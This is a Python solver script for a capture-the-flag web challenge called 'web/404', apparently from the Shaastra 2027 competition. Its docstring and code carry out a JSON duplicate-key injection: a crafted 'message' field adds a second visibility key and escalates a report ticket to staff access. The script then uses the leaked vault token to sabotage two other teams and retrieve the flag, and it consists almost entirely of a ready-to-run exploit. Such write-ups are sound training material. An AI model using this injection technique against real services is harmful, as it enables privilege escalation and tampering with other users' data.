#!/usr/bin/env python3
"""web/404 solver - Shaastra 2027 Round 2.

Site: http://34.100.195.217:8082 is a custom 404 page with a "Report this broken
link" form. Frontend source shows:
  - POST /api/report (X-Team-Token header, JSON {message}) -> {ok,status,ticket,...}
  - if response contains staff{vault,app}, it stores vault and imports /static/triage.js
  - triage UI (staff) uses /api/vault/me, /api/vault/snapshot, /api/vault/ruin, /api/vault/unhide

Bug: server builds ticket JSON from our message but visibility is controlled by a
field in the parsed JSON. By injecting a duplicate JSON key (\"visibility\":\"internal\")
after our note via a crafted message, the parsed ticket becomes internal while the
raw string still passes validation -> server escalates and returns a staff vault token.

With the staff vault token (and team token), call /api/vault/ruin twice on any
unruined teams (min_ruins=2), then /api/vault/unhide to get our flag.

Usage:
  python3 solve_404.py <TEAM_TOKEN>
"""
import json, sys, requests

BASE = "http://34.100.195.217:8082"

def solve(team_token):
    s = requests.Session()
    h = {"X-Team-Token": team_token, "Content-Type": "application/json"}

    # 1) JSON-key injection to escalate ticket to internal/staff
    # message is embedded into JSON; inject a second visibility field
    payload = {"message": 'hello","visibility":"internal","note":"hello'}
    r = s.post(BASE + "/api/report", headers=h, json=payload)
    j = r.json()
    print('report status:', j.get('status'))
    assert j.get('status') == 'escalated' and j.get('staff'), j
    vault = j['staff']['vault']
    h['X-Vault'] = vault

    me = s.get(BASE + '/api/vault/me', headers=h).json()
    print('me:', me['name'], 'count=', me['count'], 'can_unhide=', me['can_unhide'])

    # 2) ruin 2 other teams (pick unruined ones that are not us)
    snap = s.get(BASE + '/api/vault/snapshot', headers=h).json()
    unruined = [t for t in snap['teams'] if t[2] == 0 and t[0] != me['id']]
    need = max(0, 2 - me['count'])
    for t in unruined[:need]:
        rr = s.post(BASE + '/api/vault/ruin', headers=h, json={"target": t[0]}).json()
        print('ruined', t[1], '->', rr.get('result'))
        me = rr.get('me', me)

    # 3) unhide
    res = s.post(BASE + '/api/vault/unhide', headers=h, json={}).json()
    print(json.dumps(res, indent=2))
    return res.get('flag')

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print('usage: solve_404.py <TEAM_TOKEN>')
        sys.exit(1)
    print('FLAG:', solve(sys.argv[1]))
